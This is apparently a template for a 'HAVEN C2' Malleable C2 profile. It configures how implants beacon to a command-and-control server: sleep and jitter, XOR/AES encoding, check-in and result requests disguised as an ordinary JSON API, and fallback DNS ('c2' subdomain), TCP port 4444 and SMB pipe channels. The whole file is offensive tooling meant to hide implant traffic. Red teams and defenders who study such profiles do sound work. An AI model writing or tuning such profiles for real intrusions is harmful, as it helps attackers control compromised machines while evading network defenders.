# HAVEN C2 — Custom Profile Template
# Create your own custom Malleable C2 profile

# ===== Basic Settings =====
set user_agent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36";
set sleep 60;
set jitter 30;
set encryption "aes";
set xor_key 0xAA;
set base64_url_safe false;
set http_get_uri "/api/v1/";
set http_post_uri "/api/v1/";
set metadata_prepend "";
set metadata_append "";

# ===== HTTP GET =====
http-get {
    header "Host" "api.example.com";
    header "Accept" "application/json";
    header "Authorization" "Bearer <token>";
    header "User-Agent" "CustomClient/1.0";
    header "X-Request-ID" "<uuid>";
    
    parameter "format" "json";
    parameter "version" "1.0";
    parameter "cmd" "checkin";
    parameter "id" "<implant_id>";
}

# ===== HTTP POST =====
http-post {
    header "Host" "api.example.com";
    header "Content-Type" "application/json";
    header "Accept" "application/json";
    header "Authorization" "Bearer <token>";
    header "User-Agent" "CustomClient/1.0";
    header "X-Request-ID" "<uuid>";
    
    parameter "format" "json";
    parameter "version" "1.0";
    parameter "cmd" "result";
    parameter "id" "<implant_id>";
}

# ===== Metadata =====
metadata {
    prepend "";
    append "";
    xor 0xAA;
    base64 false;
    mask 0;
}

# ===== DNS =====
dns {
    domain "example.com";
    subdomain "c2";
    record_types ["TXT", "A", "AAAA"];
}

# ===== TCP =====
tcp {
    port 4444;
}

# ===== SMB =====
smb {
    pipe "custom";
}
